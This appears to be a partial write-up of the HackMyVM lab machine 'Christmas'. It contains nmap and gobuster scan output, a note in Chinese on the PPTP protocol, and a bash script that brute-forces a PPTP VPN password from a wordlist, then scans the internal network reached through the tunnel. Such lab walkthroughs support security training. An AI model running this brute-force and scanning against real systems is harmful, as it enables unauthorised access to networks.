---
date: 2025-04-12T21:28:58+08:00
title : 'HackMyVM-Christmas'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
~ » nmap -sVC -O 192.168.31.235 -p 22,80,1723 -o nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-04-12 09:28 EDT
Nmap scan report for christmas (192.168.31.235)
Host is up (0.0011s latency).

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.2p1 Debian 2+deb12u1 (protocol 2.0)
| ssh-hostkey:
|   256 dd:83:da:cb:45:d3:a8:ea:c6:be:19:03:45:76:43:8c (ECDSA)
|_  256 e5:5f:7f:25:aa:c0:18:04:c4:46:98:b3:5d:a5:2b:48 (ED25519)
80/tcp   open  http    Apache httpd 2.4.57 ((Debian))
| http-robots.txt: 4 disallowed entries
|_/ /webid /images /assets
|_http-title: Massively by HTML5 UP
|_http-server-header: Apache/2.4.57 (Debian)
1723/tcp open  pptp    linux (Firmware: 1)
MAC Address: 08:00:27:4A:EC:D1 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: Host: local; OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 8.19 seconds

~ » gobuster dir -u http://192.168.31.235/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt --random-agent  -x php,html,zip
/.php                 (Status: 403) [Size: 279]
/index.php            (Status: 200) [Size: 8958]
/images               (Status: 301) [Size: 317] [--> http://192.168.31.235/images/]
/.html                (Status: 403) [Size: 279]
/login.php            (Status: 200) [Size: 2092]
/assets               (Status: 301) [Size: 317] [--> http://192.168.31.235/assets/]
/generic.php          (Status: 200) [Size: 5909]
/elements.php         (Status: 200) [Size: 22063]
/.php                 (Status: 403) [Size: 279]
/.html                (Status: 403) [Size: 279]
/server-status        (Status: 403) [Size: 279]
Progress: 882236 / 882240 (100.00%)
===============================================================
Finished
===============================================================
```

1723/tcp open pptp 表示在 TCP 端口 1723 上检测到了一个开放的服务，并且这个服务被识别为 pptp。

pptp 是 Point-to-Point Tunneling Protocol 的缩写，它是一种用于在 IP 网络上建立点对点连接的隧道协议。它常用于远程访问和 VPN（虚拟私人网络）解决

方案，尤其是当客户端与服务器之间需要进行 PPP（Point-to-Point Protocol）会话时。

在早期的网络环境中，PPTP 是一种流行的远程访问协议，因为它相对简单并且易于设置。然而，随着时间的推移，由于其安全性的问题，PPTP 逐渐被更安全的协议如

OpenVPN、L2TP/IPsec 和 SSTP 所替代。

```text
~/ch » cat brute_pptp.sh
while read -r line ; do
    pptpsetup --create vpn --server christmas.hmv --username admin --password "$line" --encrypt --start &>/dev/null
    echo > /etc/ppp/chap-secrets
    if ip link show ppp0 &>/dev/null ; then
        echo "[+] Password: $line"
        exit 0
    else echo -en "[x] Payload: $line\r"
    fi
done < wordlists

# apt-get install pptp-linux -y
# bash brute_pptp.sh
[+] Password: princesal

119: ppp0: <POINTOPOINT,MULTICAST,NOARP,UP,LOWER_UP> mtu 1496 qdisc fq_codel state UNKNOWN group default qlen 3
    link/ppp
    inet 192.168.3.100 peer 192.168.3.1/32 scope global ppp0
       valid_lft forever preferred_lft forever
    inet6 fe80::c923:56ae:34ca:f19b peer fe80::edbd:63cd:1fa1:ee9e/128 scope link nodad
       valid_lft forever preferred_lft forever
```

可以看到多了个网卡

```text
~/workspace » nmap -sP 192.168.3.1/24 --min-rate 10000
Nmap scan report for 192.168.3.1
Host is up (0.0026s latency).
Nmap scan report for 192.168.3.100
Host is up.
Nmap done: 256 IP addresses (2 hosts up) scanned in 8.21 seconds

~ » nmap -p- 192.168.3.1 -o nmapscan/ports --min-rate 5000
Nmap scan report for 192.168.3.1
Host is up (1.4s latency).
Not shown: 57615 filtered tcp ports (no-response), 7915 closed tcp ports (reset)
PORT     STATE SERVICE
21/tcp   open  ftp
22/tcp   open  ssh
80/tcp   open  http
1723/tcp open  pptp
8384/tcp open  marathontp

Nmap done: 1 IP address (1 host up) scanned in 134.20 seconds
```
